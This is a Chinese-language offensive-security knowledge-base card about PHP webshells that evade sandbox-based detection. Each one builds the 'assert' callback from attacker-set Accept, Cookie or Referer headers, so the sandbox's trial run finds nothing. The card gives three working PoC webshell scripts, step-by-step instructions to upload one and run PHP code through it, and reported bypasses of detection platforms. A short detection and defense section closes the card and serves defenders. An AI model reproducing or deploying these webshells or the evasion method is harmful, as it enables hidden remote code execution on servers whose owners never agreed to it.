---
id: web-php-rce-webshell-header-derived-callback-sandbox-asymmetry
title: 沙盒检测的信息不对称绕过：回调函数名取自已控请求头（Accept / Cookie / Referer），平台试执行缺该值无法复现，连接时携带即恢复 assert
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-header-info-asymmetry
tags:
- php
- webshell
- av-bypass
- dynamic-detection
- sandbox
- header
- info-asymmetry
- assert
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1460
  verified_at: '2026-12-21T06:57:36+08:00'
  notes: '已对照原文（含20张截图）核对：Accept: r / Cookie set-domain-name=ass / Referer 以 ass.php 结尾三种 assert 派生 PoC、客户端设置-请求头（图17）、某沙盒在线查杀平台检出 0/1（图18）、某深度学习平台判 LEGIT（图19）、客户端在第二个冒号截断可 URL 编码改写均与原文一致；与同文 rename 卡 dedup likely_duplicate 经复核为不同链（差异源分别为文件名与请求头），保留。未实机复现。'
url: /docs/web/php/rce/web-php-rce-webshell-header-derived-callback-sandbox-asymmetry/
draft: false
kb_aliases:
- HTTP_ACCEPT 派生 assert
- Referer 派生 assert
- Cookie 派生 assert
- 请求头 信息不对等 免杀
- forward_static_call_array Referer
- 信息缺失 沙盒绕过
---

## 一句话结论

沙盒/试执行型 Webshell 检测在平台自己的请求环境里执行脚本，拿不到攻击者真实连接才有的信息；把回调函数名（assert）拆进请求头派生——`$_SERVER["HTTP_ACCEPT"]`、Cookie 或 `HTTP_REFERER`——平台试执行时缺该头就调不到 assert、判为安全，攻击者客户端带上对应请求头即可照常执行 PHP 代码。原文实测该思路绕过某沙盒在线查杀平台（检出 0/1）和某深度学习检测平台（判 LEGIT）；Referer 终版用 `forward_static_call_array` 一行实现。

## 原理

- **沙盒检测的天然缺口**：试执行发生在检测平台的 HTTP 请求里，平台不会带攻击者的自定义头/专属环境信息；攻击者连接时自带。
- **Accept 变体**：`${"pw0rd"} = $_SERVER["HTTP_ACCEPT"]."Land!"; $f = pack("H*", "13"."3f120b1655") ^ $pw0rd; array_intersect_uassoc(array($_REQUEST[$password] => ""), array(1), $f);`——请求头 `Accept: r` 时，`pack("H*","133f120b1655") ^ "rLand!"` = "assert"；沙盒请求的 Accept 不是 r → `$f` 不是 assert → 后门不执行。
- **Cookie 变体**：`$ch = $_COOKIE["set-domain-name"]; array_intersect_ukey(array($_REQUEST[$password] => 1), array(1), $ch."ert");`——请求带 `Cookie: set-domain-name=ass` 时 "ass"."ert" = "assert"。
- **Referer 终版（原文"彩蛋"）**：`$wx = substr($_SERVER["HTTP_REFERER"],-7,-4); forward_static_call_array($wx."ert", array($_REQUEST[$password]));`——Referer 以 `...ass.php` 结尾时 `substr(-7,-4)` 取到 "ass"，拼 "ert" 得 assert，`forward_static_call_array("assert", [$_REQUEST[密码]])` 执行请求里的 PHP 代码。原文提醒客户端软件会在第二个 ":" 处截断 Referer，可 URL 编码写成 `Referer: http%3a//www.target.com/ass.php`。
- **可推广的差异源**：目标 IP 唯一性、域名、特殊 Cookie、Session 字段和值、`$_SERVER` 中可被控制的值、web 根目录、操作系统等任何"检测平台没有、真实环境有"或"两边不同"的信息。
- **边界**：只对"动态试执行"有效，且平台试执行请求确实不带该信息；平台若补发常见头或做符号/污点分析则不成立；PHP 7.2+ assert 字符串执行受限；`HTTP_REFERER` 取决于受害者客户端是否发送。

## 触发条件

- 检测方以沙盒试执行方式动态判定 Webshell，且试执行请求缺少攻击者可控的头；
- 攻击者能用可自定义请求头的客户端（如 Cknife 的"设置-请求头"里填 `Accept: r`）；
- PHP 可执行 assert（<7.2）。

## 利用步骤

1. 选一个冷门回调函数作"函数机"（array_intersect_uassoc / array_intersect_ukey / forward_static_call_array）；
2. 把 assert 拆成"请求头值 + 常量"（含异或/拼接），使头缺失时派生结果不为 assert；
3. 上传脚本到目标；用客户端登录/连接时附加该请求头（Accept: r / Cookie: set-domain-name=ass / Referer 以 ass.php 结尾）；
4. 请求参数中传 PHP 代码即可执行并回显。

## PoC

```php
<?php
// 变体一：Accept: r（客户端请求头设 Accept: r）
$password = "pw0rd";
${"pw0rd"} = $_SERVER["HTTP_ACCEPT"]."Land!";
$f = pack("H*", "13"."3f120b1655") ^ $pw0rd;
array_intersect_uassoc(array($_REQUEST[$password] => ""), array(1), $f);
?>
```

```php
<?php
// 变体二：Cookie: set-domain-name=ass
$password = "pw0rd";
$ch = $_COOKIE["set-domain-name"];
array_intersect_ukey(array($_REQUEST[$password] => 1), array(1), $ch."ert");
?>
```

```php
<?php
// 变体三 / 原文彩蛋：Referer: http://www.target.com/ass.php （客户端截断时用 Referer: http%3a//www.target.com/ass.php）
$password = "pw0rd";
$wx = substr($_SERVER["HTTP_REFERER"],-7,-4);      // "...ass.php" → "ass"
forward_static_call_array($wx."ert", array($_REQUEST[$password]));
?>
```

```text
请求示例：GET /shell.php?pw0rd=phpinfo();   （附带上面对应请求头）
```

## 变体与关联

- [[web-php-rce-webshell-sandbox-rename-fileinfo-differential-evasion]]：同文另一条沙盒绕过路线——回调函数名由脚本文件名派生，利用平台重命名后再试执行的差异。
- [[web-php-rce-webshell-callback-sink-mining-manual-keywords]]：同文的冷门回调 sink 挖掘（array_udiff_assoc 等）。
- [[web-php-rce-webshell-environment-differential-evasion]]：同类"检测环境与真实环境求值不同"思路（$_SERVER 排序、QUERY_STRING、$GLOBALS、函数表下标）。
- [[web-php-rce-webshell-referer-interference-create-function-globals-evasion]]：也用 Referer，但取的是干扰串而非函数名。
- 边界：平台补齐请求头/符号执行则失效；可换其它差异源（IP、域名、Session、$_SERVER 可控值等）。

## 检测与防御

- 检测：沙盒试执行时应补齐常见请求头（Accept/Cookie/Referer 等）并对多种取值做差分求值；静态层面关注 `$_SERVER["HTTP_ACCEPT"]`、`$_COOKIE`、`HTTP_REFERER` 等外部值与 `pack("H*")`/异或/拼接组合后流入 callable 的位置。
- 防御：动态检测用完整请求环境 + 符号执行/污点分析识别"外部可控 → 回调函数名"；`disable_functions` 禁用 assert 等；`zend.assertions=-1`；上传目录禁解析。
